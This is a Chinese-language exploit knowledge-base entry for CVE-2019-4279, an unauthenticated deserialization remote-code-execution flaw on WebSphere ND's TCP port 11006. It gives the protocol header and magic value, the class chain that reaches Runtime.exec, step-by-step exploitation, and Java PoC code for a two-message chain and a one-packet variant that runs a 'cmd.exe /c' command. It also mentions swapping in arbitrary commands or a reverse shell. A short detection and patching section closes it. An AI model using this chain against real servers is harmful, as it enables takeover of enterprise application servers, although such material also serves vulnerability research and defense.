---
id: web-java-component-websphere-nd-11006-tcpnode-bcastmsgruntask-deser-rce
title: WebSphere ND 11006 反序列化 RCE（CVE-2019-4279）：TcpNodeMessage 铺垫 Neighbor + BcastMsgRunTask 调 UploadFileToAllNodes（含 RpcInvokeMessage 单包变体）
type: scenario
domain: web
path: web/java/component
technique: websphere-nd-11006-tcp-deser-tcpnodemsg-bcastmsgruntask-rce
tags:
- java
- websphere
- ibm
- nd
- deserialization
- rce
- tcp
- management-overlay
- cve-2019-4279
cve:
- CVE-2019-4279
affected_versions: WebSphere Application Server ND 9.0 / 8.5；WebSphere Virtual Enterprise V7.0（原文明确列出）
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:35:25+08:00'
  notes: 已对照原文核对：11006 管理覆盖层、魔数 963622730/0x396FB74A、TcpNodeMessage(type12)→MemberMgr→ConfirmNewNbrThroughTcp→type66/67→Neighbor、BcastMsgRunTask(type41)→RpcServerDispatcher→UploadFileToAllNodes→Runtime.exec、RpcInvokeMessage(type38) 单包变体与原文一致；影响版本 ND 9.0/8.5、Virtual Enterprise V7.0 为原文明确列出；未在真实 WebSphere 环境复跑 PoC。
url: /docs/web/java/component/web-java-component-websphere-nd-11006-tcpnode-bcastmsgruntask-deser-rce/
draft: false
kb_aliases:
- CVE-2019-4279
- WebSphere ND RCE
- 11006 反序列化
- RpcServerDispatcher
- TcpNodeMessage
- BcastMsgRunTask
- RpcInvokeMessage
- UploadFileToAllNodes
---

## 一句话结论

WebSphere ND 集群管理节点默认监听 TCP 11006（管理覆盖层），无需认证即可接收 TLS 上的序列化消息：`CfwTCPImpl` 读 8 字节头（前 4 字节魔数 `963622730`/`0x396FB74A`，后 4 字节消息长度）后 `Util.deserialize` 反序列化；先发 `TcpNodeMessage`（type 12）让服务端注册节点并把当前连接设为 Neighbor，再发 `BcastMsgRunTask`（type 41）经 `RpcServerDispatcher.ProcRunTaskOnAllNodes` 调 `Class.forName(task).newInstance().run(taskArgument)`，落到 `com.ibm.son.plugin.UploadFileToAllNodes` 的 `Runtime.exec` 执行命令；也可只发一条 `RpcInvokeMessage`（type 38）直接到 `RpcServerDispatcher.procMessage`，无需 Neighbor 铺垫（CVE-2019-4279，影响 ND 9.0/8.5、Virtual Enterprise V7.0）。

## 原理

- **入口与传输**：创建管理节点概要文件时默认开启管理覆盖层端口 11005/UDP 与 11006/TCP，11006 对外且不做身份校验；作者 PoC 用 `SSLSocket`（信任所有证书）与 11006 完成 TLS 握手后直接写字节流。
- **报文格式**：`CfwTCPImpl.completedRead` 先读 8 字节头，前 4 字节经 `Util.bytesToInt` 必须等于 `963622730`，否则丢弃连接；后 4 字节是消息长度。作者观察 StructPacker 实际打包为 9 字节前导（4 字节魔数 + 4 字节长度 + 1 字节 `0x00`），随后是序列化数据。
- **反序列化**：`AbstractTCPImpl.procReceivedMessage` 调 `Util.deserialize(byte[], off, len)` 得到 `Message` 对象，再按 `Message.type` 经 `TcpMsgTypeBasedDispatcher` 取出对应 `ProtocolTCP` 处理器循环处理。
- **第一步 TcpNodeMessage（type 12）**：`MemberMgr.procMessage` 把攻击者可控的 `ip/udpPort/tcpPort/bootTime/nodeProperty` 组装成 `Node`；新节点走 `new ConfirmNewNbrThroughTcp(peer, node, tcp, ...)`，其 `init` 用 `TCPFactory.getTCP(node.ip, node.tcpPort, ...)` 回连攻击者并 `setNextMsgProcessor`。随后服务端发 type 66（`ProcTestTcpPing` 回 type 67），type 67 处理器在 `nbrTcp.isConnected()` 时构造 `Neighbor(peer, node, nbrTcp)`，`Neighbor` 构造器执行 `tcp.setNeighbor(this)`。这一步的目的：让 `peer.forwardTcpBcast` 所需的 Neighbor 不为 null，否则第二步会空指针。
- **第二步 BcastMsgRunTask（type 41）**：`TCPBroadcastFilter` 先按 `BcastFloodMsg` 与去重表放行，`TcpMsgTypeBasedDispatcher` 路由到 `RpcServerDispatcher$ProcRunTaskOnAllNodes`，`procRunTaskOnAllNodesTcp` 先 `forwardTcpBcast`，再 `invoke(task, taskArgument)`。
- **执行 sink**：`RpcServerDispatcher.invoke(String var1, Serializable var2, ...)` 先查缓存，否则 `Class.forName(var1).newInstance()`、`init(peer)`、`run(var2)`；`com.ibm.son.plugin.UploadFileToAllNodes.run` 把 `UploadFileArgument` 的 `postProcCmd` 与保存路径拼进 `Runtime.getRuntime().exec(var1 + " " + var2)`（`equalsIgnoreCase("run")` 时直接 `exec(var2)`），命令参数完全可控。
- **单包变体 RpcInvokeMessage（type 38）**：`RpcServerDispatcher.procMessage` 直接把 `RpcInvokeMessage.func/argument` 传给同一个 `invoke`，不检查 Neighbor，也不需要 type 66/67 握手，因此一条消息即可触发；代价是少了 `forwardTcpBcast` 的广播动作，但 RCE 不依赖广播。
- **为什么成立**：11006 把“集群内部管理协议”暴露在不可信网络，协议自带反序列化且无认证；消息 type 决定处理器，处理器再用消息字段做类名加载与方法调用，形成“反序列化 + 任意类实例化 + 可控参数”的完整链。

## 触发条件

- WebSphere Application Server ND 9.0/8.5 或 WebSphere Virtual Enterprise V7.0，管理节点概要文件已创建，11006/TCP 可从攻击者网络访问。
- 服务端接受 TLS 握手（作者 PoC 用 trust-all 客户端即可）。
- classpath 中存在 `com.ibm.son.plugin.UploadFileToAllNodes` 等 `Task` 实现（默认组件）。
- 两步链还要求服务端能回连攻击者指定的 `tcpPort` 完成 Neighbor 注册；单包 `RpcInvokeMessage` 无此要求。

## 利用步骤

1. 用 trust-all 的 `SSLSocket` 连接目标 11006 并 `startHandshake()`，确认端口开放且接受 TLS。
2. 构造 `TcpNodeMessage`（type 12）：填入可控的 `ip/udpPort/tcpPort/bootTime/nodeProperty`，`Serializer.serialize` 后用 `StructPacker` 打包（8/9 字节头 + 序列化体）发送；等待约 8 秒完成 type 66/67 交换与 Neighbor 注册。
3. 构造 `BcastMsgRunTask`（type 41）：`new BcastMsgRunTask(41, "com.ibm.son.plugin.UploadFileToAllNodes", new UploadFileArgument("xx.tmp", new byte[]{0}, "cmd.exe /c <命令> && "), 1, 0, null)`，序列化打包后发送，触发 `Runtime.exec`。
4. 单包变体：`new RpcInvokeMessage(38, "com.ibm.son.plugin.UploadFileToAllNodes", new UploadFileArgument(".0osf1.tmp", new byte[]{0}, "<op> <命令> && "))`，序列化打包后直接发送，无需第一步与等待。
5. 观察命令效果（作者 PoC 弹 `mstsc.exe` 远程桌面）；后续可换任意命令、写文件或反弹 shell。

## PoC

Java 结构示意（依赖 WebSphere 内部类 `Serializer`/`StructPacker`/消息类，需目标版本 jar 在 classpath）：

```java
String command = "mstsc.exe";
SSLContext ctx = SSLContext.getInstance("SSL");
ctx.init(null, new TrustManager[]{new X509TrustManager() {
    public void checkClientTrusted(X509Certificate[] c, String a) {}
    public void checkServerTrusted(X509Certificate[] c, String a) {}
    public X509Certificate[] getAcceptedIssuers() { return null; }
}}, new SecureRandom());
SSLSocket socket = (SSLSocket) ctx.getSocketFactory().createSocket("target", 11006);
socket.startHandshake();
OutputStream os = socket.getOutputStream();

byte[] tcpNode = getTcpNodeMsgObj();       // TcpNodeMessage, type 12
byte[] runTask = getBcastMsgRunTaskObj();  // BcastMsgRunTask, type 41
os.write(new StructPacker().pack(tcpNode)); os.flush();
Thread.sleep(8000);                        // 等 type 66/67 完成 Neighbor 注册
os.write(new StructPacker().pack(runTask)); os.flush();
```

```java
// 两步链的第二个 payload
UploadFileArgument arg = new UploadFileArgument("xx.tmp", new byte[]{0}, "cmd.exe /c " + command + " && ");
byte[] runTask = Serializer.serialize(new BcastMsgRunTask(41, "com.ibm.son.plugin.UploadFileToAllNodes", arg, 1, 0, null));

// 单包变体
UploadFileArgument arg2 = new UploadFileArgument(".0osf1.tmp", new byte[]{0}, "cmd.exe /c " + command + " && ");
byte[] oneShot = Serializer.serialize(new RpcInvokeMessage(38, "com.ibm.son.plugin.UploadFileToAllNodes", arg2));
```

## 变体与关联

- 变体：两步链（TcpNodeMessage → BcastMsgRunTask）与单包链（RpcInvokeMessage type 38）；后者无 Neighbor 依赖、无回连，实战更稳。
- 变体：`invoke` 的 `task` 是类名字符串，classpath 中任意实现 `Task` 且 `run` 有危险操作的类都可替换 `UploadFileToAllNodes`；`taskArgument` 可为任意 Serializable。
- 关联：[[web-java-component-websphere-cve-2020-4450-iiop-wsif-jndi-el-rce]]（WebSphere IIOP 另一条反序列化链，协议与 sink 不同）；[[web-java-classloader-websphere-filter-memshell-chaincache-filterwrappers]]（拿到执行后的 WebSphere Filter 内存马驻留）。
- 边界：11006 被防火墙隔离、管理节点未创建、补丁已打或 classpath 缺 `UploadFileToAllNodes` 时链不成立；两步链在服务端无法回连攻击者端口时 Neighbor 注册失败。

## 检测与防御

- 检测：11006/TCP 上的 TLS 连接中出现 Java 序列化流（`AC ED 00 05`）与类名 `TcpNodeMessage`/`BcastMsgRunTask`/`RpcInvokeMessage`/`UploadFileToAllNodes`；报文前 4 字节为 `0x396FB74A`；WebSphere 日志出现异常反序列化/类加载告警。
- 防御：安装 CVE-2019-4279 补丁；不要把 11005/11006 管理覆盖层端口暴露到不可信网络（防火墙/安全组限制集群内部地址）；限制服务器出站连接；JVM 层配置反序列化白名单/过滤器；服务以最小权限运行并监控子进程创建。
